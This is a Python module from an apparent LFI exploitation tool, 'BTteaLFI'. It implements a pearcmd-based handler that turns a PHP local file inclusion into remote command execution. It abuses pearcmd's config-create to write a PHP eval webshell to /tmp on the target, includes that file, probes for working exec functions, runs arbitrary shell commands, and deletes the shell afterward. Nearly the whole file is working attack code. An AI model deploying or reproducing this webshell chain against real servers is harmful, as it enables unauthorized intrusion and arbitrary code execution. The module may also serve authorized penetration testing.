# BTteaLFI
# Copyright (C) 2024-2027 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

from lib.techniques.base import combine_injection
from lib.tamper import apply_tampers
from lib.logger import random_string
from lib.os_shell.base import BaseRceHandler


class PearcmdHandler(BaseRceHandler):

    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        self._shell_path = None
        self._shell_include_path = None
        self._pearcmd_path = self.finding.extra.get('pearcmd_path', '')
        self._shell_dir = self.finding.extra.get('shell_dir', '/tmp')
        self._pearcmd_depth = self.finding.move

    def _lfi_path(self, abs_path):
        depth = self._pearcmd_depth
        ext = self.config.suffix_ext
        if self.config.found_absolute or not depth:
            path = abs_path
        else:
            import re as _re
            rel = _re.sub(r'^[A-Za-z]:[\\/]', '', abs_path).lstrip('/')
            path = '../' * depth + rel
        if ext and path.endswith(ext):
            path = path[:-len(ext)]
        return path

    def setup(self):
        if not self._pearcmd_path:
            self.logger.debug(
                "pearcmd: no pearcmd_path in finding metadata")
            return False

        shell_name = f'bttea_os_{random_string()}.php'
        self._shell_path = f'{self._shell_dir}/{shell_name}'
        self._shell_include_path = self._lfi_path(
            self._shell_path)

        url_stub = f'<?=eval($_POST[{self._eval_key}]);?>'
        argv_part = (f'+config-create+/{url_stub}'
                     f'+{self._shell_path}')

        self.logger.debug(
            f"writing eval stub to {self._shell_path}")

        resp = self._send_pearcmd(argv_part)
        if resp == 'Q':
            return False
        if resp is None:
            self.logger.debug(
                "pearcmd config-create returned no response")
            self._shell_path = None
            self._shell_include_path = None
            return False

        for func_name in self._get_available_exec_funcs():
            test_marker = random_string()
            output = self._send_eval_lfi(
                self._shell_include_path,
                f'echo {test_marker}',
                func_name=func_name)
            if output and test_marker in output:
                self._exec_func = func_name
                self.logger.info(
                    f'pearcmd os-shell using {func_name}()',
                    bold=True)
                return True
            self.logger.debug(
                f'{func_name}: test failed')

        self._shell_path = None
        self._shell_include_path = None
        return False

    def cleanup(self):
        if self._shell_path:
            self.logger.debug(
                f"removing webshell at {self._shell_path}")
            self.execute(f'rm -f {self._shell_path}')

    def execute(self, cmd):
        if not self._shell_include_path:
            return None
        return self._send_eval_lfi(
            self._shell_include_path, cmd)

    def _send_pearcmd(self, argv_part):
        """Send a pearcmd request with argv appended to query."""
        cfg = self.config
        pearcmd_path = self._pearcmd_path
        full_payload = cfg.prefix + pearcmd_path + cfg.suffix
        full_payload = apply_tampers(cfg.tamper_names, full_payload)
        test_case = combine_injection(
            full_payload, self.inject_idx, self.parts)

        if self.finding.http_method == 'GET':
            if '?' in test_case:
                test_case += '&' + argv_part
            else:
                test_case += '?' + argv_part
            self.logger.payload(test_case)
            return self.client.send_request(url_override=test_case)
        else:
            target = cfg.target.parsed_url
            query = target.query.replace('*', '')
            if query:
                url = (f'{target.protocol}://{target.netloc}'
                       f'{target.uri}?{query}&{argv_part}')
            else:
                url = (f'{target.protocol}://{target.netloc}'
                       f'{target.uri}?{argv_part}')
            self.logger.payload(test_case)
            return self.client.send_request(
                url_override=url, post_override=test_case)
